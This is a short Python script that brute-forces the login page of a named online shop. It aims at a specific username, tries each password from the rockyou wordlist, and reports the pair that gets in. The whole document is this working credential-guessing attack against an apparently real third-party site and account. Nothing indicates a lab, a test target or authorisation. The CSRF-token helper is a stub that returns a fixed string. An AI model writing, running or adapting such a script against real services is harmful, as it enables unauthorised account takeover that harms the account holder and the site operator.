import requests
from time import sleep

LOGIN_URL = "https://smilexshop.com/auth/signin"
USERNAME = "Ovensxx"           # or iterate over a list
WORDLIST = "/rockyou.txt"

# Optional: get CSRF token (if needed)
def get_csrf():
    r = requests.get(LOGIN_URL)
    # parse the token from r.text (e.g., using BeautifulSoup)
    return "ABC123XYZ"

csrf_token = get_csrf()  # comment out if not needed

with open(WORDLIST) as f:
    for pwd in f:
        pwd = pwd.strip()
        payload = {
            "email": USERNAME,
            "password": pwd,
            "csrf_token": csrf_token
        }
        resp = requests.post(LOGIN_URL, data=payload, timeout=10)
        if "Welcome" in resp.text:  # replace with real success indicator
            print(f"[+] Success: {USERNAME}:{pwd}")
            break
        else:
            print(f"[-] {USERNAME}:{pwd} failed")
        sleep(1)  # adjust delay